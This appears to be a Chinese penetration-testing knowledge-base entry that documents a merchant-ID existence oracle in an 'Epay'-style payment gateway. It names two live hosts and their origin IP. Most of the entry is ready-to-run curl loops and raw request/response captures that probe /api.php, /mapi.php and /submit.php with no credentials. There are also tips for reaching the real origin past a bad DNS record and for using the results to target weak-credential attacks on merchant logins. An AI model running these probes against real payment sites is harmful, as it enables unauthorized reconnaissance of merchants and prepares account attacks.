# 易支付商户 ID 存在性 oracle（三入口：先查商户 / 后验签）—— fe.i6ls.com 与 pay.dtyuedan.cn（同源码同源站）

## 一句话结论
零凭据、零 Cookie 请求支付网关，服务端顺序是「先查商户存在性 → 再判缺签 → 再验签/比密钥」，因此不持有任何密钥也能逐点标定任意 pid。本条目有**三个彼此独立的 oracle**，判据各不相同，别串用：

| 入口 | 真实商户 | 不存在 | 备注 |
|---|---|---|---|
| `GET /api.php?act=query&pid=<id>&key=<32个0>` | 200 / **38B** / md5 `b3119e374cfb76e05767502cf6ab7a8d` / `{"code":-3,"msg":"商户密钥错误"}` | 200 / **37B** / md5 `75687568470d5a56cc861e96906604bf` / `{"code":-3,"msg":"商户ID不存在"}` | 主 oracle，JSON |
| `POST /mapi.php` body `act=query&pid=<id>&key=<任意无效串>` | 200 / **38B** / sha256 `b36c429d…` / `{"code":-3,"msg":"缺少签名参数"}` | 200 / **38B** / sha256 `80cc1350249beebf…` / `{"code":-1,"msg":"商户不存在！"}` | 同长度，**必须比 md5/sha256/文案**；且**必须 POST 三字段**，GET 恒 41B 假阴性 |
| `POST /submit.php` body `pid=<id>` | 200 / **1824B** / md5 `f01f5c4e11d79f7772e34da9c4319d05` / `<title>站点提示信息</title> … 缺少签名参数` | 200 / **1827B** / md5 `b1f1213a…` / `<title>站点提示信息</title> … 商户[<id>]不存在！` | HTML 回显；**该分支完全不消费 sign** |

> 注意第三行的方向：`/submit.php` 是「不存在 → 商户[x]不存在！」。三个入口的"哪一侧字节更长"并不统一，务必以文案 + hash 判定，不要跨入口套用长度经验。

同族 `act=settle / order / orders` 共用同一前置链；非法 act 回 200/27B `{"code":-5,"msg":"No Act!"}`（md5 `70035b51b81a59e171b50716437cc550`）可作阴性对照，排除「通配兜底」。

> ⚠️ **最容易踩的一条**：`/mapi.php` 用 **GET** 打时，无论 pid 是什么都恒回 200/41B `{"code":-4,"msg":"未传入任何参数"}`（逐字节相同）。这是**方法用错造成的假阴性**，不是「该端点没有 oracle」。必须用 POST + `Content-Type: application/x-www-form-urlencoded`，且带 `act/pid/key` 三字段。

> 本条与 `pay-bei-bei-shop-api-php-merchant-pid-existence-oracle-befor`（52B/56B）等属同族不同实例：缺陷同型、字节判据各不相同。本实例与 52B/56B 实例的文档示例 `pid=1001 / key=89unJUB8HZ54Hj7x4nUj56HN4nUzUJ8i` **逐字相同** → 同一套商业源码模板。fe.i6ls.com 与 pay.dtyuedan.cn 后端物理路径均为 `/www/wwwroot/pay.dtyuedan.cn`、同处源站 `81.71.88.37`，回包 sha 逐字节一致 → 同一份代码的两个 vhost。

## 前置条件
- 公网可达的 PHP 聚合支付平台（Vue3 SPA 变体，Tencent EdgeOne 前置；同源站 IP 上常挂多个 vhost）。
- 零账号 / 零 Cookie / 零 Authorization / 零签名凭据。
- `curl -sk --noproxy '*'` **直连**（走平台代理会 TLS EOF → 全阴性假结论）；桌面 Chrome UA。
- **DNS 坏 A 记录是本族常见陷阱**：pay.dtyuedan.cn 公网 DNS 解析 `156.253.107.41`，443 完全不可达（curl rc=7）；真源站 `81.71.88.37` 正常。不做 `--resolve pay.dtyuedan.cn:443:81.71.88.37` 会直接误判「站点已下线」。
- 串行间隔 ≥3s；只做点值抽样，**不做 pid 区间枚举**、不做字典式凭据强度验证（总量控制 ≤50 发/入口、≤5 分钟）。

## 步骤 0：链路自检 + 阴性对照（必做）
```bash
H='https://<pay-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
K=$(printf '0%.0s' $(seq 1 32))
# 解析异常时追加：--resolve <pay-host>:443:<origin_ip>
curl -sS -k --noproxy '*' -A "$UA" -o b0.txt -w 'http=%{http_code} size=%{size_download}\n' \
  "$H/api.php?act=zzz91407&pid=1&key=$K"
cat b0.txt    # 期望 200 / 27B {"code":-5,"msg":"No Act!"}
```
若这里拿到统一兜底页/边缘页而不是业务 JSON，后面所有阴性结论作废。

## 步骤 1：主判据 `/api.php`（阳/阴对照）
```bash
for pid in 1 99999999 1000 1001; do
  curl -sS -k --noproxy '*' -A "$UA" -o b.txt \
    -w "pid=$pid http=%{http_code} size=%{size_download} md5=" \
    "$H/api.php?act=query&pid=$pid&key=$K"
  md5sum b.txt | cut -d' ' -f1
  head -c 120 b.txt; echo
  sleep 3
done
```
实测（固定自造 key = 32 个 0）：
```
pid=1        → 200 / 37B / 75687568470d5a56cc861e96906604bf / {"code":-3,"msg":"商户ID不存在"}
pid=99999999 → 200 / 37B / 7568…（同）                        / {"code":-3,"msg":"商户ID不存在"}
pid=1000     → 200 / 38B / b3119e374cfb76e05767502cf6ab7a8d / {"code":-3,"msg":"商户密钥错误"}
pid=1001     → 200 / 38B / b3119e37…（同）                    / {"code":-3,"msg":"商户密钥错误"}
```
判据：**37B vs 38B + 两套 md5 + 两种 msg**，稳定可分且可重复。

## 步骤 2：同族 act 共用前置链（别只测 query）
```bash
for act in settle order orders; do
  curl -sS -k --noproxy '*' -A "$UA" -o b.txt -w "act=$act http=%{http_code} size=%{size_download}  " \
    "$H/api.php?act=$act&pid=1001&key=$K&out_trade_no=ZZTEST0001"
  cat b.txt; echo; sleep 3
done
```
实测：`settle / order / orders` 在 pid=1001 下全部 200/38B「商户密钥错误」→ 同一前置链，一个 oracle 覆盖查询/结算/单查/批查四类。

## 步骤 3：第二 oracle `/mapi.php`（**必须 POST**，V1 表单）
```bash
for pid in 1001 99999999 1; do
  curl -sS -k --noproxy '*' -A "$UA" -X POST "$H/mapi.php" \
    -H 'Content-Type: application/x-www-form-urlencoded' --data "pid=$pid" \
    -o m.txt -w "pid=$pid http=%{http_code} size=%{size_download} md5="
  md5sum m.txt | cut -d' ' -f1; cat m.txt; echo; sleep 3
done
```
fe.i6ls.com 实测（单 `pid` 字段即可）：
- `pid=1001` → 200 / 38B / `4a6eadbe7de6987fe47e7e3a0eb6f4e1` / `{"code":-3,"msg":"缺少签名参数"}`
- `pid=99999999` / `pid=1` → 200 / 38B / `b21445149a4d6b12a312c9488a555dde` / `{"code":-1,"msg":"商户不存在！"}`

## 步骤 3b：pay.dtyuedan.cn 实例的形态差异（GET 假阴性 + 三字段 POST）

同一份代码、同一源站（`81.71.88.37`）的另一个 vhost，`/mapi.php` 的完整契约是 `act + pid + key` 三字段：

```bash
H='https://pay.dtyuedan.cn'; IP='81.71.88.37'
C=(--noproxy '*' -sk -m 25 -A "$UA" --resolve pay.dtyuedan.cn:443:$IP)

# ① 陷阱证明：GET 形态恒落同一档（两发逐字节相同）
curl "${C[@]}" "$H/mapi.php?act=query&pid=1000&key=ZZPROBEINVALID"
curl "${C[@]}" "$H/mapi.php?act=query&pid=999999&key=ZZPROBEINVALID"
#   两发都是 200 / 41B / {"code":-4,"msg":"未传入任何参数"} ⇒ GET 形态无 oracle（假阴性）

# ② 正解：POST 三字段
curl "${C[@]}" -X POST "$H/mapi.php" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'act=query&pid=1000&key=ZZPROBEINVALID'
#   200 / 38B / {"code":-3,"msg":"缺少签名参数"}   ← 真实商户（查库命中，推进到缺签门）

curl "${C[@]}" -X POST "$H/mapi.php" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'act=query&pid=999999&key=ZZPROBEINVALID'
#   200 / 38B / {"code":-1,"msg":"商户不存在！"}   ← 不存在（查库落空）

# ③ 再进一层：补假 sign → 落到验签层
curl "${C[@]}" -X POST "$H/mapi.php" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'act=query&pid=1000&sign=00000000000000000000000000000000&sign_type=RSA'
#   200 / 41B / {"code":-3,"msg":"RSA签名校验失败"}
```

实测（2026-11-13，24 发，零 429，零写操作）：

| 请求 | 响应 | 语义 |
|---|---|---|
| GET `act=query&pid=1000&key=ZZPROBEINVALID` | 200 / 41B / sha256 `a436ab35…` / `{"code":-4,"msg":"未传入任何参数"}` | 方法用错，**假阴性** |
| GET `act=query&pid=999999&key=ZZPROBEINVALID` | 同上，逐字节相同 | 同上 |
| POST `act=query&pid=1000&key=ZZPROBEINVALID` | 200 / 38B / sha256 `b36c429d…` / `{"code":-3,"msg":"缺少签名参数"}` | **真实商户** |
| POST `act=query&pid=999999&key=ZZPROBEINVALID` | 200 / 38B / sha256 `80cc1350249beebf…` / `{"code":-1,"msg":"商户不存在！"}` | **不存在** |
| POST `act=query&pid=1000&sign=<32个0>&sign_type=RSA` | 200 / 41B / sha256 `f95f9a71a1297353…` / `{"code":-3,"msg":"RSA签名校验失败"}` | 进到验签层 |

关键推理链（写报告直接可用）：
1. `key` 填任意无效串、只改 pid，响应从「缺少签名参数」翻成「商户不存在！」 ⇒ **唯一变量是 pid**，商户查库发生在缺签判定之前。
2. 补上假 `sign` + `sign_type=RSA` 后回「RSA签名校验失败」 ⇒ 三段门顺序为 **查商户 → 缺签判定 → 验签**，oracle 的根因坐实。
3. 该 38B「商户不存在！」响应的 sha256 `80cc1350…` 与 fe.i6ls.com V2 `/api/transfer/balance` 的 pid=999999 基线（KB 28286 记 `80cc1350`）逐字节一致 ⇒ 同源代码，判据可跨实例平移。

## 步骤 4：第三 oracle `/submit.php`（V1 页面提交分支，HTML 回显）
零凭据、零 Cookie 下，`pid` 存在性判定发生在验签之前；且**该分支根本不消费 `sign`**（伪造 sign 与不传 sign 回包 md5 完全相同）。

| pid 状态 | 长度 | md5 | 正文关键串 |
|---|---|---|---|
| 不存在（如 `pid=1`） | **1827B** | `b1f1213a…`（源记录中该 digest 有 2 个 hex 位被替换串覆盖，未补全；以长度+文案为准） | `<title>站点提示信息</title> … 商户[1]不存在！` |
| 真实商户（如 `pid=1000`） | **1824B** | `f01f5c4e11d79f7772e34da9c4319d05` | `<title>站点提示信息</title> … 缺少签名参数` |

```bash
for d in 'pid=1&sign=deadbeefdeadbeef' 'pid=1' 'pid=1000' 'pid[]=1000'; do
  curl -sS -k --noproxy '*' -A "$UA" -X POST "$H/submit.php" \
    -H 'Content-Type: application/x-www-form-urlencoded' --data "$d" \
    -o s.txt -w "%{http_code} %{size_download}B md5="
  md5sum s.txt | cut -d' ' -f1
  grep -oE '商户\[[0-9]+\]不存在！|缺少签名参数' s.txt
  sleep 3
done
```
实测：
- `pid=1&sign=deadbeefdeadbeef` → 200 / 1827B / md5 `b1f1213a…` / 「商户[1]不存在！」→ **伪造 sign 没有触发验签失败**，证明验签未前置。
- `pid=1`（无 sign）→ 200 / 1827B / md5 同上（完全一致）→ 该分支不吃 sign，进一步坐实。
- `pid=1000` → 200 / 1824B / md5 `f01f5c4e11d79f7772e34da9c4319d05` / 「缺少签名参数」→ 对照态，两态可分且稳定。
- `pid[]=1000` → 200 / 1827B / md5 同上 → 数组形态被 `intval()` 归一为 1，落到「商户[1]不存在！」分支，参数类型不影响可达性。

同一 pid=1 多次请求 md5 完全一致 → 回显稳定，非随机抖动。

## 步骤 5：pid 解析宽容（intval 强转）
`pid=1001abc` / `pid=01001` / `pid=1001.0` 均判存在（`/api.php` 侧回 38B「商户密钥错误」）→ 服务端 `intval()` 强转。做判据时别用非纯数字形态下「不存在」的结论；反过来，`pid[]=1000` 这类数组会退化成 `intval(array)=1` 走 pid=1 分支，别误读成「1000 不存在」。

## 步骤 6：文档面（判据来源 + 模板指纹）
```bash
curl -sS -k --noproxy '*' -A "$UA" "$H/doc/v1_legacy_api.html" -o doc.html -w '%{http_code} %{size_download}\n'
# 实测 200 / 39009B
grep -oE 'act=(query|settle|order|orders|refund)' doc.html | sort -u
```
文档含 `act=query|settle|order|orders|refund` 枚举、MD5 签名规则（非空参数去 sign/sign_type，按 ASCII 升序拼 `a=b&c=d`，尾接 KEY 后 md5 小写）、PID 与网关地址配置说明。
示例 `pid=1001` / `key=89unJUB8HZ54Hj7x4nUj56HN4nUzUJ8i` 为模板占位（实测该 key 对 1000/1001 均回「商户密钥错误」）；该示例串与姊妹实例逐字相同，可直接用于确认「同源码商业模板」。

## 判据速查
| 观测 | 结论 |
|---|---|
| `/api.php` 200/38B「商户密钥错误」md5 b3119e37… | 真实商户（已过存在性判断，进入密钥校验） |
| `/api.php` 200/37B「商户ID不存在」md5 75687568… | 不存在 / oracle 可用 |
| `/api.php` act=settle/order/orders 同型分叉 | 枚举面覆盖结算/下单/批查 |
| `act=<乱填>` → 200/27B「No Act!」 | 阴性对照有效，排除通配兜底 |
| POST `/mapi.php` 38B 两态 md5/sha256 不同 | 第二 oracle 成立（勿只看长度） |
| **GET** `/mapi.php` → 200/41B「未传入任何参数」 | **方法用错，假阴性**；换 POST 三字段重测 |
| POST `/mapi.php` `act=query&pid=<x>&key=<任意>` → 38B「缺少签名参数」 | 真实商户（key 值不被消费于此门） |
| POST `/mapi.php` 补假 sign+`sign_type=RSA` → 41B「RSA签名校验失败」 | 已过缺签门，进到验签层（顺序证明） |
| 同响应 sha256 与姊妹实例 V2 接口基线一致 | 同源代码，判据可平移 |
| POST `/submit.php` 1827B「商户[x]不存在！」 | 不存在；且证明验签未前置 |
| POST `/submit.php` 1824B「缺少签名参数」md5 f01f5c4e… | 真实商户 |
| `/submit.php` 带伪造 sign 与不带 sign 同 md5 | 该分支不消费 sign（判据最强的一条） |
| `/submit.php` `pid[]=` 落到 pid=1 分支 | intval 归一，勿误判 |
| 任意 key 仍同一文案 | 签名含服务端 KEY，零凭据不可伪造（止步于枚举） |
| 所有 pid 完全同形 | 不成立，或边缘层统一改写 |

## 常见失败原因
1. **走平台 mitm/HTTP 代理**：TLS EOF 或响应体被改写 → 全阴性假结论。必须 `--noproxy '*'`（python 用 `trust_env=False` / `ProxyHandler({})`）。本条三个 oracle 全部要求直连。
2. **`/mapi.php` 用 GET 打**：恒回 41B「未传入任何参数」，所有 pid 一模一样 → 误判「无 oracle」。必须 POST + `application/x-www-form-urlencoded` + `act/pid/key` 三字段。
3. **DNS 坏 A 记录**：pay.dtyuedan.cn 公网 A 记录 `156.253.107.41` 的 443 无响应（rc=7），不 `--resolve ...:443:81.71.88.37` 会误判「站点已下线」。先看是连接层失败还是应用层失败。
4. **漏传 `key` 或字段名写错**：落到另一条分支，别把它的返回当「不存在」。
5. **只试 pid=1/99999999 就下结论**：该族真实商户在 4 位短号段（1000/1001），先从文档示例取正控。
6. **只比长度**：`/mapi.php` 两态都是 38B，必须比 md5/sha256 或 msg。
7. **跨入口套用判据**：`/api.php` 是「真实商户字节更长」，`/submit.php` 是「不存在字节更长」，方向相反。
8. **把 `/submit.php` 的 HTML 当统一错误页**：两态 1824B vs 1827B、md5 不同、文案不同，是业务级分支不是泛化兜底；先用 pid=1000 拿正控再下结论。
9. **请求过密被限流/空回**：先降速重测，勿把限流当二分结论。
10. **把「商户密钥错误 / 缺少签名参数」当鉴权绕过**：它只证明 pid 存在，业务未执行、资金未动、无数据读取。
11. **打错 host**：商户面板在 `/user/*`（新版为 SPA `/user/<module>/<action>`）；`/api.php`、`/mapi.php`、`/submit.php` 在支付网关域。

## 证伪条件
① 对必然存在的 pid 也回「不存在」→ 分叉不成立；
② 不同 pid 的响应在长度与 md5/sha256 上完全一致 → 无 oracle；
③ GET 与 POST 形态都恒同一档 → 该实例未暴露 oracle（先排除方法用错）；
④ 加任意 key 后所有 pid 一律「商户密钥错误」→ 说明先比密钥后查商户；
⑤ `/submit.php` 侧：伪造 sign 若返回验签失败/签名错误而非「商户[x]不存在！」，则验签已前置，该 oracle 不成立。

## 影响与边界
- **影响**：零凭据标定任意 pid 是否为本平台真实商户，可与商户注册/登录面串联，为授权内弱凭据验证提供精确打击面。`/submit.php` 额外说明「验签前置缺失」是该模板的通用缺陷，可用于快速判断同族实例是否存在同型问题。
- **未取得**：任何商户密钥、余额、结算记录、订单列表；未做 pid 区间枚举（仅少量手写点值）；未发起任何支付/退款/转账/提现。
- 严重度：本条整体 medium（覆盖三入口/多实例）；单看 `/mapi.php` 存在性 oracle 为 low（finding 3827 定级 low）。归类 info-leak；根因属 auth-validate control（验签未前置于业务前置检查）。

## 原始请求 / 回包留档

### /api.php 主 oracle
```http
GET /api.php?act=query&pid=1001&key=00000000000000000000000000000000 HTTP/1.1
Host: <pay-host>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/131.0.0.0

HTTP/1.1 200 OK
{"code":-3,"msg":"商户密钥错误"}          ← 38B / md5 b3119e374cfb76e05767502cf6ab7a8d
```
```http
GET /api.php?act=query&pid=99999999&key=00000000000000000000000000000000 HTTP/1.1
Host: <pay-host>

HTTP/1.1 200 OK
{"code":-3,"msg":"商户ID不存在"}          ← 37B / md5 75687568470d5a56cc861e96906604bf
```

### /mapi.php 第二 oracle（POST 形态）
```http
POST /mapi.php HTTP/1.1
Host: <pay-host>
Content-Type: application/x-www-form-urlencoded

pid=99999999

HTTP/1.1 200 OK
{"code":-1,"msg":"商户不存在！"}          ← 38B / md5 b21445149a4d6b12a312c9488a555dde
```

### /mapi.php 三字段形态（pay.dtyuedan.cn，零凭据）
```http
POST /mapi.php HTTP/1.1
Host: pay.dtyuedan.cn
Content-Type: application/x-www-form-urlencoded

act=query&pid=1000&key=ZZPROBEINVALID

HTTP/1.1 200 OK
{"code":-3,"msg":"缺少签名参数"}          ← 38B / sha256 b36c429d…（真实商户）
```
```http
POST /mapi.php HTTP/1.1
Host: pay.dtyuedan.cn
Content-Type: application/x-www-form-urlencoded

act=query&pid=999999&key=ZZPROBEINVALID

HTTP/1.1 200 OK
{"code":-1,"msg":"商户不存在！"}          ← 38B / sha256 80cc1350249beebf…
```
```http
POST /mapi.php HTTP/1.1
Host: pay.dtyuedan.cn
Content-Type: application/x-www-form-urlencoded

act=query&pid=1000&sign=00000000000000000000000000000000&sign_type=RSA

HTTP/1.1 200 OK
{"code":-3,"msg":"RSA签名校验失败"}       ← 41B / sha256 f95f9a71a1297353…
```
```http
GET /mapi.php?act=query&pid=1000&key=ZZPROBEINVALID HTTP/1.1
Host: pay.dtyuedan.cn

HTTP/1.1 200 OK
{"code":-4,"msg":"未传入任何参数"}        ← 41B / sha256 a436ab35…（GET 形态恒此档 = 假阴性）
```

### /submit.php 第三 oracle（验签未前置的证据）
```http
POST /submit.php HTTP/1.1
Host: <pay-host>
Content-Type: application/x-www-form-urlencoded

pid=1&sign=deadbeefdeadbeef

HTTP/1.1 200 OK                          ← 1827B / md5 b1f1213a…
<title>站点提示信息</title> … 商户[1]不存在！
```
```http
POST /submit.php HTTP/1.1
Host: <pay-host>
Content-Type: application/x-www-form-urlencoded

pid=1

HTTP/1.1 200 OK                          ← 1827B / md5 与上一发完全一致 → 不吃 sign
<title>站点提示信息</title> … 商户[1]不存在！
```
```http
POST /submit.php HTTP/1.1
Host: <pay-host>
Content-Type: application/x-www-form-urlencoded

pid=1000

HTTP/1.1 200 OK                          ← 1824B / md5 f01f5c4e11d79f7772e34da9c4319d05
<title>站点提示信息</title> … 缺少签名参数
```
```http
POST /submit.php HTTP/1.1
Host: <pay-host>
Content-Type: application/x-www-form-urlencoded

pid[]=1000

HTTP/1.1 200 OK                          ← 1827B / intval(array)=1 → 落到 pid=1 分支
<title>站点提示信息</title> … 商户[1]不存在！
```